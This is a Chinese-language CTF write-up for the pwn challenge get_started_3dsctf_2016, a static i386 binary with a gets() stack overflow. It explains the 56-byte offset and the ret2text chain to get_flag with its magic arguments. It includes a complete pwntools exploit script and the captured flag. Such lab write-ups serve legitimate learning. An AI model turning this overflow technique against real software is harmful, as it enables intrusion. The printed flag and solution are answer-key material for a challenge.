---
title: 'get_started_3dsctf_2016 题解'
date: 2026-12-06 19:48:15
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2text
  - i386
  - 静态链接
categories:
  - - CTF题解
    - Pwn
---

# get_started_3dsctf_2016 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | 3DSCTF 2016（get_started） |
| Arch | `i386-32-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x8048000)` |
| Stripped | `No` |
| 链接方式 | **静态链接**（728KB，无 libc 依赖） |
| libc | 不适用（静态） |
| 远端 | `f264bef5104776e029479302.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 思路

`main` 里是 `char v4[56]` 加 `gets(v4)`，但反汇编是 `sub esp, 0x3Ch` 直接开局，**没有 `push ebp`**。所以 buffer 之后**紧贴返回地址**，偏移是 **0x38 = 56**，不是 56+4 = 60。

`get_flag(a1, a2)` 仅在 `a1 == 0x308cd64f && a2 == 0x195719d1` 时 `fopen("flag.txt")` 并逐字符打印。注意是相对路径。

i386 是 cdecl，参数直接摆在返回地址之后，不需要 gadget 传参。

## 0x02 利用

链条：`b'A' * 56 + p32(get_flag) + p32(exit) + p32(0x308cd64f) + p32(0x195719d1)`。

返回地址选 `exit()`，既干净收尾，又让静态 glibc 的全缓冲 stdout 得以 flush。不然 flag 只是待在缓冲区里，进程一崩就什么都收不到。

两个坑：

- 偏移别照 hexrays 的 `v4[56]` 再 +4 去算。`main` 无 frame pointer，buffer 直接贴返回地址，是 56。用 `cyclic` 实测：EIP=0x6161616f，`cyclic_find` 就是 56。
- `pwnkit init` 对静态二进制会失败（patchelf 没法 `--set-interpreter`，静态 ELF 没有 PT_INTERP）。静态题跳过 chlibc，手动照模板写 exp，`context.arch` 改 i386。

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='i386', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './get_started'
e = ELF('./get_started')
# 静态链接，无 libc 依赖，pwnkit chlibc 对本题不适用
try:
    libc = e.libc
except Exception:
    libc = None
host = "f264bef5104776e029479302.tcp-ctf2.dasctf.com"
port = 9999
if args['RE']:
    io = remote(host, port, ssl=bool(args['SSL']), sni=host)
else:
    io = process('./get_started')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))


def main():
    OFFSET = 0x38        # main 无 push ebp：buffer 后直接就是返回地址（实测 56，不是 60）
    GET_FLAG = 0x80489A0
    ARG1 = 0x308CD64F    # get_flag 要求 a1 == 0x308cd64f
    ARG2 = 0x195719D1    #             a2 == 0x195719d1

    # 32 位 cdecl：参数直接摆在返回地址之后
    payload = b'A' * OFFSET + p32(GET_FLAG) + p32(e.sym['exit']) + p32(ARG1) + p32(ARG2)
    sl(payload)
    print(io.recvall(timeout=5).decode('latin-1', 'ignore'))


if __name__ == '__main__':
    main()
```

## 0x04 Flag

```
CTF2{5814d42b-f181-46a7-9556-c900f7d979ef}
```
